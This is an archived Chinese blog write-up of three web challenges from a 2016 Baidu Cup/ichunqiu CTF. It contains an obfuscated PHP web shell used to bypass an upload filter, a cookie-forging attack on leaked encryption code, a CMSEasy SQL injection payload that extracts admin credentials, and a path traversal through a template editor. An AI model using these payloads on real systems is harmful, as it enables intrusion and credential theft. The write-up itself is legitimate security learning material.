---
title: 百度杯 CTF夺旗大赛 ---ichunqiu // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2016-ichunqiu-September.html
published_at: '2016-09-05'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 比赛一结束我肯定就会写文章的 这一次白师傅差点就带我飞了
license: 版权归原作者所有
content_hash: sha256:a49d04ffd1909f3c6c2825b517d37aa952b94b92e95b45e5c267bea1be531091
---

> **原文标题**：百度杯 CTF夺旗大赛 ---ichunqiu // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2016-ichunqiu-September.html>
> **发布日期**：2016-09-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20160905

第一周

# Upload

[![](./images/01.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-22-18-22.jpg)

什么文件都能上传 但是过滤了 <？和php

上传 内容为

```
<script language=pHp>$a = chr("97").ssert;$a($_POST[a]);</script>
```

密码为a 菜刀连一下 查看源代码能看到上传地质为 /u/1.php

[![](./images/02.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-22-36-46.jpg)

就能找到flag了

[![](./images/03.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-22-37-21.jpg)

# Code

这是一个原题 还好玩了NUCA的练习赛
[原题链接

](<http://www.hetianlab.com/html/news/news-2016072907.html>)

[![](./images/04.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-22-40-51.jpg)

构造view-source:[http://909016d9650e4ced96fbbfc0b0f61f69d1996142d4d34845.game.ichunqiu.com/index.php?jpg=index.php并解码。得到index.php的源码内容，如下所示](http://909016d9650e4ced96fbbfc0b0f61f69d1996142d4d34845.game.ichunqiu.com/index.php?jpg=index.php%E5%B9%B6%E8%A7%A3%E7%A0%81%E3%80%82%E5%BE%97%E5%88%B0index.php%E7%9A%84%E6%BA%90%E7%A0%81%E5%86%85%E5%AE%B9%EF%BC%8C%E5%A6%82%E4%B8%8B%E6%89%80%E7%A4%BA)
[![](http://oayoilchh.bkt.clouddn.com/2016-09-03-22-42-59.jpg)](http://oayoilchh.bkt.clouddn.com/2016-09-03-22-42-59.jpg)
可以看到一个正则 将 `-` 改为`config` 这个正则等下会用到

然后根据原题的writeup 这个题目应该也是有一个`.idea/workspace.xml`的文件泄露
我们访问一下

[![](./images/05.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-22-46-39.jpg)

我们会看到一个名字叫`fl3g_ichunqiu.php`的文件 根据wp 我们知道这是一个加密算法文件 读取一下 根据 上面的正则 我们知道 应该访问的是`index.php?jpg=fl3gconfigichuqiu.php` 再解码得到加密函数

```php
<?php
/**
* Created by PhpStorm.
* Date: 2015/11/16
* Time: 1:31
*/
error_reporting(E_ALL || ~E_NOTICE);
include('config.php');
function random($length, $chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdefghijklmnopqrstuvwxyz') {
   $hash = '';
   $max = strlen($chars) - 1;
   for($i = 0; $i < $length; $i++)	{
       $hash .= $chars[mt_rand(0, $max)];
   }
   return $hash;
}

function encrypt($txt,$key){
   for($i=0;$i<strlen($txt);$i++){
       $tmp .= chr(ord($txt[$i])+10);
   }
   $txt = $tmp;
   $rnd=random(4);
   $key=md5($rnd.$key);
   $s=0;
   for($i=0;$i<strlen($txt);$i++){
       if($s == 32) $s = 0;
       $ttmp .= $txt[$i] ^ $key[++$s];
   }
   return base64_encode($rnd.$ttmp);
}
function decrypt($txt,$key){
   $txt=base64_decode($txt);
   $rnd = substr($txt,0,4);
   $txt = substr($txt,4);
   $key=md5($rnd.$key);

   $s=0;
   for($i=0;$i<strlen($txt);$i++){
       if($s == 32) $s = 0;
       $tmp .= $txt[$i]^$key[++$s];
   }
   for($i=0;$i<strlen($tmp);$i++){
       $tmp1 .= chr(ord($tmp[$i])-10);
   }
   return $tmp1;
}
$username = decrypt($_COOKIE['user'],$key);
if ($username == 'system'){
   echo $flag;
}else{
   setcookie('user',encrypt('guest',$key));
   echo "â®(â¯â½â°)â­";
}
?>
```

最后用wp的poc 得到了16个加密密文 用burp跑一下就能得到flag了

```
flag{92b5f008-4cfb-4f16-abdb-3475e2d0f543}
```

# YeserCMS

MD 什么YeserCMS 明明是cmseasy

[![](./images/06.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-22-58-52.jpg)

管理员账户是amdin
我先找一下后台好了 访问`robots.txt`
发现两个重要的地方

[![](./images/07.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-22-59-47.jpg)

一个是后台地址 一个好像也是告诉我flag 在flag.php 里面 但是直接访问读不出来

百度一下cmseasy的漏洞 找到一个payload

```
xajax=Postdata&xajaxargs[0]=<xjxquery><q>detail=xxxxxxNaN</q></xjxquery>xajax=Postdata&xajaxargs[0]=<xjxquery><q>detail=xxxxxx',(UpdateXML(1,CONCAT(0x5b,mid((SELECT/**/GROUP_CONCAT(concat(username,'|',password)) from yesercms_user),20,50),0x5d),1)),NULL,NULL,NULL,NULL,NULL,NULL)-- </q></xjxquery>
```

两次url编码后post注入 注入点是`/celive/live/header.php`

[![](./images/08.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-23-49-59.jpg)

拼接一下得到flag的md5值

[![](./images/09.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-03-23-55-46.jpg)

解密出来是 `Yser231`
访问 /index.php?admin_dir=admin&site=default
进入到后台

[![](./images/10.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2016-09-04-00-02-56.jpg)

然后就各种找getshell 没有一个成功
后来发现 有一个地方 模版>当前模版编辑

[![](./images/11.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/16-ichunqiu-sep-01.jpg)

点击`编辑`并抓包

[![](./images/12.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/16-ichunqiu-set-02.jpg)

改id为`../../flag.php`
get flag
`flag{0873701b-aa86-4d7c-b785-3f2c57650157}`

EOFCHECKSUM_OK
